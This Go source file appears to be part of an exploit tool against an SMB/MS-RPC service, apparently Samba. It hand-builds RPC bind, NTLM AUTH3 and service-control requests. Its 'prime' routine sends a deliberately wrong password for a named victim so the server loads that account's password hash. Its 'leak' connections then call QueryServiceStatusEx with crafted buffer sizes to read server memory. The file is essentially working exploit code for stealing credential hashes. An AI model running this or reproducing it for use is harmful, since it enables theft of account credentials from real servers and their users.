package main

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"time"
)

func dbg(format string, args ...any) {
	if os.Getenv("SAMBAV_DEBUG") != "" {
		fmt.Fprintf(os.Stderr, "[debug] "+format+"\n", args...)
	}
}

const (
	svcctlSCManagerConnect = 0x00000001
	svcctlSvcQueryStatus   = 0x00000004

	rpcAuthNTLM       = 10
	rpcAuthLevelInteg = 5

	rpcFirstFrag = 0x01
	rpcLastFrag  = 0x02

	rpcTypeRequest  = 0x00
	rpcTypeResponse = 0x02
	rpcTypeFault    = 0x03
	rpcTypeBind     = 0x0b
	rpcTypeBindAck  = 0x0c
	rpcTypeAuth3    = 0x10
)

var (
	scmrAbstractUUID = []byte{0x81, 0xbb, 0x7a, 0x36, 0x44, 0x98, 0xf1, 0x35, 0xad, 0x32, 0x98, 0xf0, 0x38, 0x00, 0x10, 0x03}
	ndrTransferUUID  = []byte{0x04, 0x5d, 0x88, 0x8a, 0xeb, 0x1c, 0xc9, 0x11, 0x9f, 0xe8, 0x08, 0x00, 0x2b, 0x10, 0x48, 0x60}
)

type RPCConn struct {
	smb        *SMB2Client
	callID     uint32
	maxXmit    uint32
	assocGroup uint32
}

type rpcBindResult struct {
	MaxTFrag   uint16
	MaxRFrag   uint16
	AssocGroup uint32
	CallID     uint32
	AuthData   []byte
}

func makeRPCHeader(pduType byte, fragLen uint16, authLen uint16, callID uint32) []byte {
	h := make([]byte, 16)
	h[0] = 5
	h[1] = 0
	h[2] = pduType
	h[3] = rpcFirstFrag | rpcLastFrag
	binary.LittleEndian.PutUint32(h[4:8], 0x10)
	binary.LittleEndian.PutUint16(h[8:10], fragLen)
	binary.LittleEndian.PutUint16(h[10:12], authLen)
	binary.LittleEndian.PutUint32(h[12:16], callID)
	return h
}

// buildBindData builds the MSRPCBind body (56 bytes).
func buildBindData(assocGroup uint32) []byte {
	b := make([]byte, 56)
	putU16(b, 0, 4280)
	putU16(b, 2, 4280)
	putU32(b, 4, assocGroup)
	b[8] = 1 // ctx_num
	// ctx item at 12:
	putU16(b, 12, 0) // ContextID
	b[14] = 1        // TransItems
	b[15] = 0        // Reserved
	copy(b[16:32], scmrAbstractUUID)
	putU16(b, 32, 2) // abstract version major
	putU16(b, 34, 0) // minor
	copy(b[36:52], ndrTransferUUID)
	putU16(b, 52, 2) // transfer syntax version major
	putU16(b, 54, 0)
	return b
}

func buildBindPDU(assocGroup uint32, callID uint32, authData []byte, authType, authLevel byte) []byte {
	bind := buildBindData(assocGroup)
	if authData == nil {
		h := makeRPCHeader(rpcTypeBind, uint16(16+len(bind)), 0, callID)
		return append(h, bind...)
	}
	pad := (4 - ((16 + len(bind)) % 4)) % 4
	pduData := make([]byte, 0, len(bind)+pad+8+len(authData))
	pduData = append(pduData, bind...)
	for i := 0; i < pad; i++ {
		pduData = append(pduData, 0xff)
	}
	sec := make([]byte, 8)
	sec[0] = authType
	sec[1] = authLevel
	sec[2] = byte(pad)
	sec[3] = 0
	putU32(sec, 4, 79231)
	pduData = append(pduData, sec...)
	pduData = append(pduData, authData...)
	h := makeRPCHeader(rpcTypeBind, uint16(16+len(pduData)), uint16(len(authData)), callID)
	return append(h, pduData...)
}

func buildAuth3PDU(callID uint32, authData []byte, authType, authLevel byte) []byte {
	pduData := make([]byte, 0, 4+8+len(authData))
	pduData = append(pduData, ' ', ' ', ' ', ' ')
	sec := make([]byte, 8)
	sec[0] = authType
	sec[1] = authLevel
	sec[2] = 0
	sec[3] = 0
	putU32(sec, 4, 79231)
	pduData = append(pduData, sec...)
	pduData = append(pduData, authData...)
	h := makeRPCHeader(rpcTypeAuth3, uint16(16+len(pduData)), uint16(len(authData)), callID)
	return append(h, pduData...)
}

func parseBindAck(raw []byte) (*rpcBindResult, error) {
	if len(raw) < 16 {
		return nil, errors.New("short RPC bind response")
	}
	typ := raw[2]
	fragLen := int(getU16(raw, 8))
	authLen := int(getU16(raw, 10))
	callID := getU32(raw, 12)
	if fragLen > len(raw) {
		fragLen = len(raw)
	}
	if typ == rpcTypeFault {
		var status uint32
		if len(raw) >= 28 {
			status = getU32(raw, 24)
		}
		return nil, fmt.Errorf("RPC bind fault 0x%08x", status)
	}
	if typ != rpcTypeBindAck {
		return nil, fmt.Errorf("unexpected RPC bind response type 0x%x", typ)
	}
	pdu := raw[16:fragLen]
	if len(pdu) < 8 {
		return nil, errors.New("short bind_ack body")
	}
	res := &rpcBindResult{
		MaxTFrag:   getU16(pdu, 0),
		MaxRFrag:   getU16(pdu, 2),
		AssocGroup: getU32(pdu, 4),
		CallID:     callID,
	}
	// Context item result: find via SecondaryAddr length.
	if len(pdu) < 10 {
		return nil, errors.New("short bind_ack secondary addr")
	}
	secAddrLen := int(getU16(pdu, 8))
	off := 10 + secAddrLen
	off = (off + 3) &^ 3
	if off+4 <= len(pdu) {
		ctxNum := int(pdu[off])
		_ = ctxNum
	}
	if authLen > 0 {
		if authLen > fragLen-16 {
			return nil, errors.New("bad bind_ack auth len")
		}
		res.AuthData = append([]byte(nil), raw[fragLen-authLen:fragLen]...)
	}
	return res, nil
}

func newRPCConn(smb *SMB2Client) *RPCConn {
	return &RPCConn{smb: smb, callID: 1, maxXmit: 4280}
}

func (r *RPCConn) bind(assocGroup uint32) (*rpcBindResult, error) {
	pdu := buildBindPDU(assocGroup, r.callID, nil, 0, 0)
	if err := r.smb.writePipe(pdu); err != nil {
		return nil, err
	}
	raw, err := r.smb.readPipe()
	if err != nil {
		return nil, err
	}
	res, err := parseBindAck(raw)
	if err != nil {
		return nil, err
	}
	r.callID++
	r.assocGroup = res.AssocGroup
	if res.MaxRFrag != 0 {
		r.maxXmit = uint32(res.MaxRFrag)
	}
	return res, nil
}

// bindWithAuth performs an NTLM authenticated bind. It deliberately does not
// require the credentials to be valid: the server performs the NTOWF lookup
// before rejecting a bad password, which is the priming step.
func (r *RPCConn) bindWithAuth(assocGroup uint32, user, password, domain string) error {
	type1Raw := buildNTLMType1(false)
	type1Flags := getU32(type1Raw, 12)
	pdu := buildBindPDU(assocGroup, r.callID, type1Raw, rpcAuthNTLM, rpcAuthLevelInteg)
	dbg("auth bind assoc=0x%x callid=%d type1=%d pdu=%d", assocGroup, r.callID, len(type1Raw), len(pdu))
	if err := r.smb.writePipe(pdu); err != nil {
		return err
	}
	raw, err := r.smb.readPipe()
	if err != nil {
		return err
	}
	dbg("bind_ack raw=%d hex=%x", len(raw), raw)
	res, err := parseBindAck(raw)
	if err != nil {
		return err
	}
	dbg("bind_ack assoc=0x%x callid=%d auth=%d", res.AssocGroup, res.CallID, len(res.AuthData))
	if len(res.AuthData) == 0 {
		return errors.New("bind_ack has no NTLM challenge")
	}
	ch, err := parseNTLMChallenge(res.AuthData)
	if err != nil {
		return err
	}
	dbg("challenge flags=0x%x targetinfo=%d", ch.Flags, len(ch.TargetInfo))
	type3, _, respFlags, err := buildNTLMType3(type1Flags, type1Raw, ch, ch.Raw, user, password, domain, false, false)
	if err != nil {
		return err
	}
	dbg("type3 len=%d flags=0x%x hex=%x", len(type3), respFlags, type3)
	auth3 := buildAuth3PDU(res.CallID, type3, rpcAuthNTLM, rpcAuthLevelInteg)
	dbg("auth3 len=%d", len(auth3))
	// Impacket sends AUTH3 and closes without waiting for the server's final
	// NTLM result. The server processes AUTH3 asynchronously and loads the
	// account's NTOWF while verifying the (wrong) response. Give it a moment
	// before the SMB session is torn down.
	if err := r.smb.writePipe(auth3); err != nil {
		return err
	}
	time.Sleep(100 * time.Millisecond)
	return nil
}

func (r *RPCConn) call(opnum uint16, body []byte) ([]byte, error) {
	callID := r.callID
	r.callID++
	pduData := make([]byte, 8+len(body))
	putU32(pduData, 0, uint32(len(body))) // alloc_hint
	putU16(pduData, 4, 0)                 // ctx_id
	putU16(pduData, 6, opnum)
	copy(pduData[8:], body)
	h := makeRPCHeader(rpcTypeRequest, uint16(16+len(pduData)), 0, callID)
	pdu := append(h, pduData...)
	if err := r.smb.writePipe(pdu); err != nil {
		return nil, err
	}

	var answer []byte
	for {
		raw, err := r.smb.readPipe()
		if err != nil {
			return nil, err
		}
		if len(raw) < 16 {
			return nil, errors.New("short RPC response")
		}
		typ := raw[2]
		flags := raw[3]
		fragLen := int(getU16(raw, 8))
		authLen := int(getU16(raw, 10))
		if fragLen > len(raw) {
			fragLen = len(raw)
		}
		if typ == rpcTypeFault {
			var status uint32
			if len(raw) >= 28 {
				status = getU32(raw, 24)
			}
			return nil, fmt.Errorf("RPC fault 0x%08x", status)
		}
		if typ != rpcTypeResponse {
			return nil, fmt.Errorf("unexpected RPC response type 0x%x", typ)
		}
		if fragLen < 24 {
			return nil, errors.New("short RPC response fragment")
		}
		pdu := raw[24:fragLen]
		if authLen > 0 {
			authTotal := authLen + 8
			if len(pdu) < authTotal {
				return nil, errors.New("bad RPC auth trailer")
			}
			sec := pdu[len(pdu)-authTotal : len(pdu)-authLen]
			padLen := int(sec[2])
			pdu = pdu[:len(pdu)-authTotal]
			if padLen > 0 && padLen <= len(pdu) {
				pdu = pdu[:len(pdu)-padLen]
			}
		}
		answer = append(answer, pdu...)
		if flags&rpcLastFrag != 0 {
			break
		}
	}
	return answer, nil
}

// ---- SCMR calls ----

func (r *RPCConn) openSCManagerW() ([20]byte, error) {
	var handle [20]byte
	// lpMachineName and lpDatabaseName are NULL pointers (4-byte zero
	// referents), followed by dwDesiredAccess.
	body := make([]byte, 12)
	putU32(body, 8, svcctlSCManagerConnect)
	resp, err := r.call(15, body)
	if err != nil {
		return handle, err
	}
	if len(resp) < 24 {
		return handle, errors.New("short ROpenSCManagerW response")
	}
	copy(handle[:], resp[:20])
	if e := getU32(resp, 20); e != 0 {
		return handle, fmt.Errorf("ROpenSCManagerW error 0x%08x", e)
	}
	return handle, nil
}

func (r *RPCConn) openServiceW(scm [20]byte, service string) ([20]byte, error) {
	var handle [20]byte
	nameUTF16 := utf16le(service + "\x00")
	body := make([]byte, 0, 20+12+len(nameUTF16)+4+4)
	body = append(body, scm[:]...)
	var hdr [12]byte
	units := uint32(len(nameUTF16) / 2)
	putU32(hdr[:], 0, units) // MaximumCount
	putU32(hdr[:], 4, 0)     // Offset
	putU32(hdr[:], 8, units) // ActualCount
	body = append(body, hdr[:]...)
	body = append(body, nameUTF16...)
	for len(body)%4 != 0 {
		body = append(body, 0)
	}
	var access [4]byte
	putU32(access[:], 0, svcctlSvcQueryStatus)
	body = append(body, access[:]...)
	resp, err := r.call(16, body)
	if err != nil {
		return handle, err
	}
	if len(resp) < 24 {
		return handle, errors.New("short ROpenServiceW response")
	}
	copy(handle[:], resp[:20])
	if e := getU32(resp, 20); e != 0 {
		return handle, fmt.Errorf("ROpenServiceW error 0x%08x", e)
	}
	return handle, nil
}

func (r *RPCConn) queryServiceStatusEx(svc [20]byte, offered int) ([]byte, int, uint32, error) {
	body := make([]byte, 28)
	copy(body[:20], svc[:])
	putU32(body, 20, 0) // InfoLevel = SERVICE_STATUS_PROCESS (0)
	putU32(body, 24, uint32(offered))
	answer, err := r.call(40, body)
	if err != nil {
		return nil, 0, 0, err
	}
	if len(answer) < 4 {
		return nil, 0, 0, errors.New("short QueryServiceStatusEx NDR response")
	}
	cnt := int(getU32(answer, 0))
	if cnt < 0 || 4+cnt > len(answer) {
		return nil, 0, 0, fmt.Errorf("invalid NDR array count %d", cnt)
	}
	buf := append([]byte(nil), answer[4:4+cnt]...)
	pad := (4 - (cnt % 4)) % 4
	tail := 4 + cnt + pad
	if tail+8 > len(answer) {
		return buf, 0, 0, nil
	}
	needed := int(getU32(answer, tail))
	errcode := getU32(answer, tail+4)
	return buf, needed, errcode, nil
}

// ---- leak connections ----

type LeakConn struct {
	smb        *SMB2Client
	rpc        *RPCConn
	hsvc       [20]byte
	assocGroup uint32
}

func openLeakConn(server, user, password, domain, service string) (*LeakConn, error) {
	smb, err := dialSMB(server, user, password, domain)
	if err != nil {
		return nil, err
	}
	return finishOpenLeakConn(smb, service)
}

// openLeakConnTimeout opens a leak connection whose whole lifetime is bounded
// by timeout (dial + negotiate + auth + RPC setup + leak).
func openLeakConnTimeout(server, user, password, domain, service string, timeout time.Duration) (*LeakConn, error) {
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	smb, err := dialSMBDeadline(server, user, password, domain, timeout, time.Now().Add(timeout))
	if err != nil {
		return nil, err
	}
	return finishOpenLeakConn(smb, service)
}

func finishOpenLeakConn(smb *SMB2Client, service string) (*LeakConn, error) {
	rpc := newRPCConn(smb)
	res, err := rpc.bind(0)
	if err != nil {
		smb.Close()
		return nil, err
	}
	_ = res
	scm, err := rpc.openSCManagerW()
	if err != nil {
		smb.Close()
		return nil, err
	}
	hsvc, err := rpc.openServiceW(scm, service)
	if err != nil {
		smb.Close()
		return nil, err
	}
	return &LeakConn{smb: smb, rpc: rpc, hsvc: hsvc, assocGroup: rpc.assocGroup}, nil
}

func (l *LeakConn) close() {
	if l != nil && l.smb != nil {
		l.smb.Close()
	}
}

func (l *LeakConn) leakOnce(offered int) ([]byte, int, uint32, error) {
	return l.rpc.queryServiceStatusEx(l.hsvc, offered)
}

// prime performs a failing NTLM bind as victim, pinned to assocGroup.
func prime(server, smbUser, smbPass, smbDomain, victim, victimDomain string, assocGroup uint32) {
	smb, err := dialSMB(server, smbUser, smbPass, smbDomain)
	if err != nil {
		dbg("prime dialSMB failed: %v", err)
		return
	}
	defer smb.Close()
	rpc := newRPCConn(smb)
	wrong := "Wrong" + "AAAAAAAAAAA" + "!1"
	if err := rpc.bindWithAuth(assocGroup, victim, wrong, victimDomain); err != nil {
		dbg("prime bindWithAuth failed: %v", err)
	} else {
		dbg("prime bindWithAuth sent OK for victim=%s assoc=0x%x", victim, assocGroup)
	}
}
